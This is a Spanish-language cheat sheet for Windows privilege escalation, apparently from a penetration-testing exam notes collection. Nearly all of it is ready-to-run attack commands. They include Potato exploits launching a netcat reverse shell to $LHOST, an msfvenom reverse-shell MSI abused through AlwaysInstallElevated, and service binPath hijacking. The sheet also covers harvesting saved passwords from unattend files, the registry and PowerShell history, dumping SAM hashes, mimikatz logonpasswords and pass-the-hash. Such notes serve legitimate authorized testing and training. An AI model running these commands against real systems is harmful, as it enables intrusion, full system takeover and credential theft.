# Comandos — Escalada de privilegios en Windows

> Tienes una shell de usuario. Objetivo: **SYSTEM / Administrator**. Consulta **LOLBAS**: <https://lolbas-project.github.io>
> Variables: `$LHOST` (tu Kali), `$IP` (víctima).

## 🧭 Ruta rápida

1. Sitúate: `whoami /priv`, `whoami /groups`, `systeminfo`, `net user %username%`.
2. **`whoami /priv`** → si ves **SeImpersonate/SeAssignPrimaryToken** (típico en servicios/IIS/MSSQL) → *Potato* → SYSTEM. (sección 1) — suele ser la vía más rápida.
3. **Servicios mal configurados**: binario escribible, ruta sin comillas, permisos de servicio. (sección 2)
4. **AlwaysInstallElevated** (dos claves de registro a 1) → MSI malicioso. (sección 3)
5. **Credenciales guardadas**: ficheros de desatendido, registro, `cmdkey`, historial de PowerShell. (sección 4)
6. Lanza **winPEAS / PowerUp** en paralelo, pero entiende el hallazgo. (sección 0)
7. **Kernel/parches** (`systeminfo` → wesng) como recurso si lo demás falla. (sección 6)
- **Si te atascas:** repasa privilegios de token, servicios y credenciales guardadas; ahí está el 90% de las vías.

---

## 0. Enumeración automática

```powershell
.\winPEASany.exe > loot\winpeas.txt
powershell -ep bypass -c ". .\PowerUp.ps1; Invoke-AllChecks"
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended"
```

## 0b. Enumeración manual

```cmd
whoami /priv & whoami /groups & whoami /all
systeminfo
hostname & ipconfig /all
net user & net user %username% & net localgroup administrators
wmic qfe get HotFixID,InstalledOn          :: parches instalados
netstat -ano                                :: puertos (¿algo en localhost?)
tasklist /svc
```

## 1. Privilegios de token (lo más rentable)

```cmd
whoami /priv
```
- **SeImpersonatePrivilege / SeAssignPrimaryTokenPrivilege** → *Potato* → SYSTEM:
```cmd
PrintSpoofer.exe -i -c cmd
PrintSpoofer.exe -c "c:\temp\nc.exe $LHOST 443 -e cmd"
GodPotato -cmd "cmd /c whoami"
JuicyPotatoNG.exe -t * -p cmd.exe -a "/c whoami"
```
Elige según versión de Windows (PrintSpoofer/GodPotato cubren la mayoría modernas; JuicyPotato para 2016 y anteriores).
- **SeBackupPrivilege** → copiar SAM/SYSTEM y volcar hashes (sección 5).
- **SeRestore / SeTakeOwnership** → apropiarte de binarios de servicio.
- **SeDebugPrivilege** → volcar memoria de lsass / inyectar.

## 2. Servicios mal configurados

```cmd
:: Servicios y permisos sobre ellos
accesschk.exe /accepteula -uwcqv "%USERNAME%" *      :: servicios modificables por mí
accesschk.exe /accepteula -uwcqv "Everyone" *
sc qc <servicio>                                      :: config (binPath, cuenta)
:: Binario del servicio escribible → reemplázalo y reinicia
sc config <servicio> binPath= "C:\temp\rev.exe"
net stop <servicio> & net start <servicio>
:: o si no puedo reiniciar el servicio pero arranca al boot: espera/fuerza reinicio
```

**Opciones:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `accesschk -uwcqv` | *user, write, check, quiet, verbose* | comprueba permisos de escritura sobre servicios |
| `sc qc` | *query config* | muestra la configuración del servicio |
| `sc config binPath=` | — | cambia el binario que ejecuta el servicio |
- **Unquoted service path** (ruta con espacios, sin comillas):
```cmd
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows\\" | findstr /i /v """
:: Coloca C:\Program.exe o "C:\Program Files\Sub\..." según la ruta
```
- **Permisos sobre la clave de registro del servicio** → cambia el ImagePath.

## 3. AlwaysInstallElevated

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
:: si ambos = 0x1 → MSI se ejecuta como SYSTEM
```
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f msi -o rev.msi
```
```cmd
msiexec /quiet /qn /i C:\temp\rev.msi
```

## 4. Credenciales guardadas

```cmd
:: Ficheros de instalación desatendida
type C:\Windows\Panther\Unattend.xml
type C:\Windows\Panther\Autounattend.xml
type C:\Windows\System32\sysprep\sysprep.xml
:: Autologon en el registro
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>nul | findstr /i "DefaultUserName DefaultPassword"
:: Credenciales guardadas / runas
cmdkey /list
runas /savecred /user:administrator "C:\temp\rev.exe"
:: Buscar contraseñas en ficheros
findstr /si password *.txt *.xml *.ini *.config 2>nul
:: Historial de PowerShell
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
:: Claves WiFi, navegadores, gestores… (winPEAS las lista)
```

## 5. Volcado de hashes / secrets

```cmd
:: Con SeBackupPrivilege o shadow copy
reg save HKLM\SAM sam.save & reg save HKLM\SYSTEM system.save
```
```bash
impacket-secretsdump -sam sam.save -system system.save LOCAL
```
```
:: mimikatz (si ya eres admin/SYSTEM)
privilege::debug
sekurlsa::logonpasswords
lsadump::sam
```
El hash NT obtenido → pass-the-hash a otras máquinas (ver [05-Active-Directory.md](05-Active-Directory.md)).

## 6. Kernel / parches

```cmd
systeminfo > systeminfo.txt
```
```bash
python wesng/wes.py systeminfo.txt -i "Elevation of Privilege"
searchsploit <KBxxxxxxx / version de Windows>
# Clásicos: MS16-032, MS16-135, PrintNightmare (CVE-2021-34527), etc.
```

## 7. Scheduled tasks

```cmd
schtasks /query /fo LIST /v | findstr /i "TaskName Run Author"
:: tarea que ejecuta un script/binario escribible → inyecta tu comando
```

## Qué llevarte

- [ ] SYSTEM/Administrator obtenido y **vector documentado**.
- [ ] `proof.txt` con `type` **y** `ipconfig` en pantalla ([../Informe/Capturas-obligatorias.md](../Informe/Capturas-obligatorias.md)).
- [ ] Hashes/credenciales → `loot/` (pass-the-hash, reutilización en el dominio).
